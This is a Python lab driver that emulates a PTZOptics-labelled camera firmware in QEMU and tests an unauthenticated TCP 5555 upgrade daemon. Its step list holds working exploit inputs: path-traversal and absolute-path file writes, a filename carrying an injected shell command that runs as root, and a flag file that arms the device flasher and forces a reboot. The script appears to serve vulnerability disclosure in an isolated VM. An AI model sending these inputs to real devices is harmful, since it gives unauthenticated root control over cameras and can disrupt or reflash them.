#!/usr/bin/env python3
"""B05-07 full-system emulation driver: unauthenticated TCP 5555 push against the vendor daemon.

Boots the UNMODIFIED vendor rootfs of V600S_F2.HI_V6.3.29_24M_20250507.img (JFFS2 at 0x380000,
ARM/uClibc, Hi3516A) as an initramfs on qemu-system-arm -M virt with the Debian armmp kernel,
then runs poc_5555.py against the guest's TCP 5555 port through a 127.0.0.1 hostfwd.

Lab adaptations (all documented in the report):
  * newc initramfs packed from the extracted tree + 4 virtio kernel modules of the host kernel;
  * /init (INIT_SH below) loads the modules, creates an EMPTY /home/arm_version_file so that the
    vendor /home/vhd_start.sh takes its normal service branch (without it the script enters the
    STM32 auto-upgrade branch and exits), then execs the vendor /sbin/init;
  * guest-side evidence (ls, md5sum, netstat) is collected through the vendor's own serial console
    shell (/etc/inittab: `::respawn:/sbin/getty -L ttyS000 115200 vt100 -n root -I "Auto login as
    root ..."`), driven over QEMU stdin. rcS, vhd_start.sh, inittab and every vendor binary are
    unchanged;
  * the VM has no MTD device and no SoC peripherals: nothing is really flashed.

usage: vm_poc.py --rootfs <extracted_rootfs> --out <evidence_dir> [--max-wait 150]
"""
import argparse
import datetime
import hashlib
import json
import os
import re
import shlex
import socket
import stat
import subprocess as sp
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
import poc_5555  # noqa: E402

KDIR = Path.home() / "datasets/kernels/arm_virt"
KERNEL = KDIR / "vmlinuz-6.1.0-50-armmp"
MODULES = ["virtio_mmio", "failover", "net_failover", "virtio_net"]
GUEST_IP = "192.168.100.88"
VM_NAME = "B05-07-poc"

INIT_SH = r"""#!/bin/sh
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
echo "B05-07 lab init: vendor rootfs initramfs, only /home/arm_version_file added"
mount -t proc proc /proc
mount -t sysfs sysfs /sys
for mod in virtio_mmio failover net_failover virtio_net
do
    insmod "/lab/$mod.ko"
    echo "insmod $mod rc=$?"
done
umount /sys
umount /proc
: >/home/arm_version_file
echo "B05-07 lab init: exec /sbin/init"
exec /sbin/init
"""

PAYLOAD = b"PTZOPTICS-B05-07 UNAUTHENTICATED WRITE PROOF via TCP 5555\n" * 4

# Each step: one unauthenticated 'D' push, then guest evidence commands collected after a delay.
# (id, srcfilename, md5 mode, payload, [(delay_s, console command), ...])
STEPS = [
    # 1: bare name -> saved relative to the daemon's cwd (/home), no "/dev/" prefix
    (1, "poc_cwd.txt", "auto", PAYLOAD, [
        (0.5, "readlink /proc/$(pidof upgrade)/cwd; ls -l /home/poc_cwd.txt; md5sum /home/poc_cwd.txt; "
              "head -c 53 /home/poc_cwd.txt; echo")]),
    # 2: "../" is not sanitised
    (2, "../home/poc_b05_07_traversal", "auto", PAYLOAD, [
        (0.5, "ls -l /home/poc_b05_07_traversal; md5sum /home/poc_b05_07_traversal")]),
    # 3: absolute path accepted
    (3, "/etc/poc_b05_07_absolute", "auto", PAYLOAD, [
        (0.5, "ls -l /etc/poc_b05_07_absolute; md5sum /etc/poc_b05_07_absolute")]),
    # 4: control - the client-supplied MD5 is the only gate
    (4, "poc_wrongmd5.txt", "wrong", PAYLOAD, [
        (0.5, "ls -l /home/poc_wrongmd5.txt")]),
    # 5: the name is pasted into popen("/usr/bin/md5sum " + name) -> command injection as root
    (5, "x; id > poc_b05_07_cmdin;", "auto", b"A", [
        (0.5, "cat /home/poc_b05_07_cmdin; ls -l /home/poc_b05_07_cmdin")]),
    # 6: an "image" where the flasher thread looks for it
    (6, "../dev/poc_plain.img", "auto", PAYLOAD, [
        (0.5, "ls -l /dev/poc_plain.img; md5sum /dev/poc_plain.img")]),
    # 7: create the flag file that arms the vendor mtd_upgrade_func thread (0x14a4c-0x14a9c);
    #    it kills all services and reboots the guest, so the VM ends with this step
    (7, "../dev/onvif_upgrade_flag", "auto", b"", [
        (6, "ls -l /dev/onvif_upgrade_flag /dev/poc_plain.img; netstat -lntp | grep ':5555 '")]),
]


def newc(rootfs, init):
    """Pack the tree into a newc cpio in memory (no host mknod, symlinks kept as links)."""
    buf = bytearray()
    ino = 0

    def add(name, perm, data=b"", major=0, minor=0):
        nonlocal ino
        ino += 1
        nb = os.fsencode(name) + b"\0"
        fields = [ino, perm, 0, 0, 2 if stat.S_ISDIR(perm) else 1, 0, len(data), 0, 0, major, minor, len(nb), 0]
        buf.extend(b"070701" + "".join("%08x" % x for x in fields).encode() + nb)
        buf.extend(b"\0" * (-len(buf) % 4))
        buf.extend(data)
        buf.extend(b"\0" * (-len(buf) % 4))

    for p in sorted(rootfs.rglob("*")):
        rel = p.relative_to(rootfs).as_posix()
        st = p.lstat()
        if stat.S_ISLNK(st.st_mode):
            add(rel, stat.S_IFLNK | 0o777, os.fsencode(os.readlink(p)))
        elif stat.S_ISDIR(st.st_mode):
            add(rel, stat.S_IFDIR | (0o1777 if rel == "tmp" else 0o755))
        elif stat.S_ISREG(st.st_mode):
            add(rel, st.st_mode, p.read_bytes())
        else:
            raise ValueError("unexpected entry " + rel)
    n_tree = ino
    add("dev/console", stat.S_IFCHR | 0o600, major=5, minor=1)
    add("dev/null", stat.S_IFCHR | 0o666, major=1, minor=3)
    add("lab", stat.S_IFDIR | 0o755)
    for mod in MODULES:
        add("lab/" + mod + ".ko", 0o100644, (KDIR / "modules" / (mod + ".ko")).read_bytes())
    add("init", 0o100755, init)
    add("TRAILER!!!", 0)
    buf.extend(b"\0" * (-len(buf) % 512))
    return bytes(buf), n_tree


class VM:
    def __init__(self, out, cpio):
        self.out = out
        self.console = out / "console.log"
        existing = sp.run(["pgrep", "-a", "qemu-system"], capture_output=True).stdout
        if re.search(rb"-name %s\b" % VM_NAME.encode(), existing):
            sys.exit("a %s VM is already running" % VM_NAME)
        with socket.socket() as s5555, socket.socket() as s80:
            s5555.bind(("127.0.0.1", 0))
            s80.bind(("127.0.0.1", 0))
            self.p5555 = s5555.getsockname()[1]
            self.p80 = s80.getsockname()[1]
        net = "user,id=n0,restrict=on,ipv6=off,net=192.168.100.0/24,host=192.168.100.1,dhcpstart=" + GUEST_IP
        net += ",hostfwd=tcp:127.0.0.1:%d-%s:5555" % (self.p5555, GUEST_IP)
        net += ",hostfwd=tcp:127.0.0.1:%d-%s:80" % (self.p80, GUEST_IP)
        self.cmd = ["qemu-system-arm", "-name", VM_NAME, "-M", "virt,highmem=off", "-cpu", "cortex-a15",
                    "-accel", "tcg", "-m", "512", "-smp", "1", "-no-user-config", "-nodefaults", "-no-reboot",
                    "-display", "none", "-monitor", "none", "-serial", "stdio",
                    "-kernel", str(KERNEL), "-initrd", str(cpio),
                    "-append", "console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 rdinit=/init loglevel=4 panic=-1",
                    "-netdev", net, "-device", "virtio-net-device,netdev=n0,mac=52:54:00:05:07:01"]
        (out / "qemu.command").write_text(shlex.join(self.cmd) + "\n")
        self.proc = None
        self.ncmd = 0
        self.t0 = None

    def boot(self):
        self.t0 = time.monotonic()
        self.serial = self.console.open("wb")
        self.err = (self.out / "qemu.stderr").open("wb")
        self.proc = sp.Popen(self.cmd, stdin=sp.PIPE, stdout=self.serial, stderr=self.err)

    def alive(self):
        return self.proc is not None and self.proc.poll() is None

    def wait_console(self, needle, timeout):
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            if needle.encode() in self.console.read_bytes():
                return True
            if not self.alive():
                return False
            time.sleep(0.25)
        return False

    def guest_cmd(self, cmd, timeout=20):
        """Run one shell line in the guest's serial console shell (vendor auto-login root shell).

        The line "echo Bnn; cmd; echo Enn:$?" is typed on the console; the answer is the console
        text between the two marker lines (exact-line matches, so the tty echo cannot match)."""
        self.ncmd += 1
        n = self.ncmd
        btag, etag = "B%02d" % n, "E%02d" % n
        off0 = self.console.stat().st_size
        try:
            self.proc.stdin.write(("echo %s; { %s ; } 2>&1; echo %s:$?\n" % (btag, cmd, etag)).encode())
            self.proc.stdin.flush()
        except (BrokenPipeError, OSError):
            return None  # QEMU is gone (guest rebooted with -no-reboot)
        stop = time.monotonic() + timeout
        while time.monotonic() < stop and self.alive():
            with self.console.open("rb") as f:
                f.seek(off0)
                raw = f.read()
            m = re.search(rb"\r?\n" + btag.encode() + rb"\r?\n(.*?)\r?\n" + etag.encode() + rb":(\d+)\r?\n", raw, re.S)
            if m:
                text = m.group(1).decode("latin1").replace("\r", "")
                (self.out / ("guest_cmd%02d.txt" % n)).write_text(
                    "$ %s\n%s\n[rc=%s] [t=+%ss after the 5555 listener appeared]\n" % (cmd, text, m.group(2).decode(), self.rel()))
                return text
            time.sleep(0.25)
        return None

    def rel(self):
        return round(time.monotonic() - self.t_listen, 1) if getattr(self, "t_listen", None) else 0.0

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(5)
            except sp.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()
        for h in (getattr(self, "serial", None), getattr(self, "err", None)):
            if h and not h.closed:
                h.close()
        return self.proc.returncode if self.proc else None


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--rootfs", required=True)
    ap.add_argument("--out", required=True, help="evidence directory (must not exist)")
    ap.add_argument("--max-wait", type=int, default=150, help="seconds to wait for the 5555 listener")
    ap.add_argument("--only", help="comma separated step ids to run (default: all)")
    a = ap.parse_args()
    out = Path(a.out).resolve()
    out.mkdir(parents=True, exist_ok=False)
    scratch = out.parent / "_vm_poc_scratch"
    scratch.mkdir(exist_ok=True)
    (out / "lab_init.sh").write_text(INIT_SH)
    cpio, n_tree = newc(Path(a.rootfs), INIT_SH.encode())
    cpio_path = scratch / "poc.cpio"
    cpio_path.write_bytes(cpio)
    log = (out / "driver.log").open("w")
    t0 = time.monotonic()

    def say(s):
        line = "[%6.1fs] %s" % (time.monotonic() - t0, s)
        print(line, flush=True)
        log.write(line + "\n")
        log.flush()

    vm = VM(out, cpio_path)
    res = {"vm": VM_NAME, "kernel": str(KERNEL), "rootfs_entries": n_tree, "cpio_bytes": len(cpio),
           "started": datetime.datetime.now().astimezone().isoformat(timespec="seconds"),
           "hostfwd": {"5555": vm.p5555, "80": vm.p80}, "steps": []}
    ok = False
    try:
        vm.boot()
        say("QEMU pid %d, %d rootfs entries, hostfwd 127.0.0.1:%d -> guest %s:5555" % (vm.proc.pid, n_tree, vm.p5555, GUEST_IP))
        say("vendor console shell logged in: %s" % vm.wait_console("root login on", 150))
        time.sleep(2)
        vm.proc.stdin.write(b"\n")
        vm.proc.stdin.flush()
        time.sleep(1)
        listening = None
        deadline = time.monotonic() + a.max_wait
        while time.monotonic() < deadline and vm.alive():
            listening = vm.guest_cmd("netstat -lntp 2>/dev/null | grep ':5555 '", 15)
            if listening and ":5555" in listening:
                break
            time.sleep(2)
        if not (listening and ":5555" in listening):
            say("FAIL: guest never listened on 5555")
            vm.guest_cmd("netstat -lntup; ps", 20)
            raise SystemExit(3)
        vm.t_listen = time.monotonic()
        say("guest is listening: %s" % " | ".join(listening.strip().splitlines()))
        res["steps"].append({"step": 0, "guest_netstat_5555": listening.strip()})
        vm.guest_cmd("netstat -lntp; ps | grep -E 'upgrade|lighttpd|nvt'; id", 25)

        only = [int(x) for x in a.only.split(",")] if a.only else None
        for sid, name, md5mode, data, ev in STEPS:
            if only and sid not in only:
                continue
            lines = []
            r = poc_5555.push("127.0.0.1", vm.p5555, name, data, md5mode, timeout=20, log=lines.append)
            (out / ("poc%d_push.txt" % sid)).write_text("\n".join(lines) + "\n")
            (out / ("poc%d_reply1.bin" % sid)).write_bytes(r["reply1"])
            (out / ("poc%d_reply2.bin" % sid)).write_bytes(r["reply2"])
            for l in lines:
                say("step%d %s" % (sid, l))
            step = {"step": sid, "name": name, "size": len(data), "client_md5": r["request"]["client_md5"],
                    "reply1": r.get("reply1_decoded"), "reply2": r.get("reply2_decoded"), "guest_evidence": []}
            res["steps"].append(step)
            for delay, cmd in ev:
                time.sleep(delay)
                g = vm.guest_cmd(cmd, 25)
                say("step%d +%ss guest: %s" % (sid, delay, " / ".join((g or "NO ANSWER").strip().splitlines())))
                step["guest_evidence"].append({"after_s": delay, "cmd": cmd, "output": g})
            time.sleep(2)
        vm.ncmd += 0
        if only is None or 7 in only:
            # the armed flasher thread kills every service and reboots: wait for the guest to go down
            say("waiting up to 60 s for the vendor flasher thread to finish (it reboots the guest)")
            end = time.monotonic() + 60
            while vm.alive() and time.monotonic() < end:
                time.sleep(1)
            res["guest_rebooted_after_arming"] = not vm.alive()
            say("guest rebooted after arming: %s" % res["guest_rebooted_after_arming"])
        ok = True
    finally:
        res["running_before_stop"] = vm.alive()
        res["qemu_exit"] = vm.stop()
        res["stopped"] = datetime.datetime.now().astimezone().isoformat(timespec="seconds")
        res["ok"] = ok
        (out / "result.json").write_text(json.dumps(res, indent=2) + "\n")
        raw = vm.console.read_bytes().decode("latin1").replace("\r", "")
        (out / "upgrade_daemon.log").write_text(
            "".join(l + "\n" for l in raw.splitlines() if re.search(r"upgrade\.c|libhttpd|cmd_type", l)))
        say("VM stopped, qemu exit=%s" % res["qemu_exit"])
        log.close()
        cpio_path.unlink(missing_ok=True)
        scratch.rmdir()
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
